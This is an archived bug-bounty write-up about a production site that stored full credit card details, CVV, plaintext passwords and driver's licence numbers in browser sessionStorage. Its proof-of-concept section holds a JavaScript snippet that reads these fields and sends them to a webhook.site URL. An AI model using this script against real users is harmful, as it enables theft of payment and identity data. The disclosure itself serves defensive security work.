# Full Credit Card Data in SessionStorage

- **Source URL:** https://medium.com/@cybernomad42/full-credit-card-data-in-sessionstorage-a-real-world-web-security-breakdown-c1ac4e8169e2?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20261210024554/https://medium.com/@cybernomad42/full-credit-card-data-in-sessionstorage-a-real-world-web-security-breakdown-c1ac4e8169e2
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9753 (id 9753)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# **Full Credit Card Data in SessionStorage: A Real-World Web Security Breakdown**

## **Full Credit Card, Password & ID Stored in Plaintext**

A real-world disclosure of a critical web security flaw: full credit card details, login credentials, and government-issued ID numbers stored in plaintext in the browser’s memory. Discovered and responsibly disclosed via a public Vulnerability Disclosure Program (VDP) on HackerOne.

## Summary

This report documents a critical vulnerability discovered on the production website of a global company. The issue involved the storage of highly sensitive personal and financial data in plaintext using browser-accessible mechanisms like sessionStorage and cookies.

## Exposed Data:

- Full credit card number (PAN), expiration date, and CVV
- Driver’s license number
- Plaintext password
- Full user profile: name, email, phone number, address

### This data was:

- Not encrypted, hashed, or protected in any way
- Persisted across multiple authenticated pages
- Accessible to JavaScript, browser extensions, and DevTools
- Easily exfiltrated using a simple proof-of-concept script, with no need for XSS or elevated privileges

## Technical Overview

Upon user login, the application stored the following fields in the browser’s sessionStorage, all in plaintext:

creditCardNumber 

creditCardExpireMonth 

creditCardExpireYear 

cvvNumber 

skinnyPassword 

driversLicense 

personalAddress1 

firstName 

lastName 

email 

phone


Any JavaScript running in the session context — whether from third-party libraries, browser extensions, or future XSS injection — could silently access and leak this data without the user’s knowledge.

## Proof of Concept

A basic exfiltration script, which can be executed from the browser console or by a malicious browser extension:

var stealthImage = new Image();

stealthImage.src = “[https://webhook.site/your-custom-url](https://webhook.site/your-custom-url)?" +

“cc=” + encodeURIComponent(sessionStorage.getItem(“creditCardNumber”)) +

“&cvv=” + encodeURIComponent(sessionStorage.getItem(“cvvNumber”)) +

“&expMonth=” + encodeURIComponent(sessionStorage.getItem(“creditCardExpireMonth”)) +

“&expYear=” + encodeURIComponent(sessionStorage.getItem(“creditCardExpireYear”)) +

“&dl=” + encodeURIComponent(sessionStorage.getItem(“driversLicense”)) +

“&pwd=” + encodeURIComponent(sessionStorage.getItem(“skinnyPassword”)) +

“&email=” + encodeURIComponent(sessionStorage.getItem(“email”)) +

“&phone=” + encodeURIComponent(sessionStorage.getItem(“phone”)) +

“&url=” + encodeURIComponent(window.location.href);

document.body.appendChild(stealthImage);


This code was successfully tested and confirmed data exfiltration via [Webhook.site](https://webhook.site/), demonstrating real-world risk even in the absence of a direct XSS vector.

## Security Standards Violated

**PCI DSS 3.2**

## Get Patryk Kieszek’s stories in your inbox

Join Medium for free to get updates from this writer.

Storing full credit card numbers and CVV data on the client side post-authentication is explicitly forbidden.

**OWASP Secure Storage Guidelines**

Client-side mechanisms such as sessionStorage and localStorage should not be used to store sensitive data.

**GDPR / CCPA**

Regulations mandate the secure handling, processing, and storage of personal and financial information.

## Vendor Response

The issue was submitted through the company’s public HackerOne VDP. The initial response categorized it as Informative, based on the following rationale:

*“The present issue appears to be a self-XSS, which is not directly exploitable or would require convincing the user to copy/paste the JavaScript payload into the vulnerable field.”*


This response focuses on exploitability in the current session but fails to address the underlying architectural risk: sensitive information stored in browser-accessible memory can be abused via client-side injections, browser extensions, or supply chain vulnerabilities.

A re-evaluation request was submitted along with a proof of concept and confirmation of partial mitigations implemented post-report.

## Security Takeaways

- Never store sensitive information such as credit card numbers or plaintext passwords on the client side
- Treat all client-side storage as exposed
- Avoid assuming “no XSS now = no risk” — attack surfaces evolve
- Build secure-by-design architecture from the start

## About the Researcher

**cybernomad42**

Freelance penetration tester and bug bounty hunter.

Security consultant specializing in client-side vulnerabilities, web application security, and compliance.
